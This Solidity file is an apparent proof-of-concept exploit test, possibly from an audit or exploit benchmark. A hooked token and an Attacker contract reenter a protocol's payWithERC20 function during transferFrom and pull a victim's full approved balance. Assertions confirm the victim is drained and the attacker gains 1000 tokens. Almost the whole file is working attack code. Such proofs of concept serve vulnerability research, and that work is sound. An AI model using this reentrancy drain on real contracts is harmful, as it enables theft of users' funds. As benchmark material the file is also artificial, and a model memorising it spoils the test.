// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintPay_260_L08_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

interface IHookReceiver_260_L08_r1 {
    function onTokenReceived(uint256 amount) external;
}

contract HookToken_260_L08_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    address public hookTarget;
    bool public hookEnabled;
    bool public inHook;

    function decimals() external pure returns (uint8) {
        return 18;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");

        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;

        if (hookEnabled && !inHook && to == hookTarget) {
            inHook = true;
            IHookReceiver_260_L08_r1(to).onTokenReceived(amount);
            inHook = false;
        }

        return true;
    }

    function setHook(address target, bool enabled) external {
        hookTarget = target;
        hookEnabled = enabled;
    }
}

contract Attacker_260_L08_r1 is IHookReceiver_260_L08_r1 {
    IBlueprintPay_260_L08_r1 public blueprint;
    HookToken_260_L08_r1 public token;
    address public victim;
    uint256 public reenterAmount;
    bool public reentered;

    constructor(IBlueprintPay_260_L08_r1 _blueprint, HookToken_260_L08_r1 _token, address _victim) {
        blueprint = _blueprint;
        token = _token;
        victim = _victim;
    }

    function attack(uint256 outerAmount, uint256 innerAmount) external {
        reenterAmount = innerAmount;
        blueprint.payWithERC20(address(token), outerAmount, victim, address(this));
    }

    function onTokenReceived(uint256) external override {
        require(msg.sender == address(token), "only token");
        if (!reentered) {
            reentered = true;
            blueprint.payWithERC20(address(token), reenterAmount, victim, address(this));
        }
    }
}

contract Exploit_260_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        HookToken_260_L08_r1 token = new HookToken_260_L08_r1();
        address victim = address(0xBEEF);
        token.mint(victim, 1000);

        Attacker_260_L08_r1 attacker = new Attacker_260_L08_r1(IBlueprintPay_260_L08_r1(address(blueprint)), token, victim);

        _victim(victim);
        _attacker(address(attacker));
        _protocol(address(blueprint));
        _measureToken(address(token));

        // Normal admin setup: enable the payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 1000);

        // Victim approves exactly the normal create-agent cost.
        vm.prank(victim);
        token.approve(address(blueprint), 1000);

        // Attacker enables the hook so the token reenters during transferFrom.
        token.setHook(address(attacker), true);

        // Outer pull of 1; hook reenters and pulls the remaining 999.
        attacker.attack(1, 999);

        assertEq(token.balanceOf(victim), 0, "victim not drained");
        assertEq(token.balanceOf(address(attacker)), 1000, "attacker did not gain");
    }
}
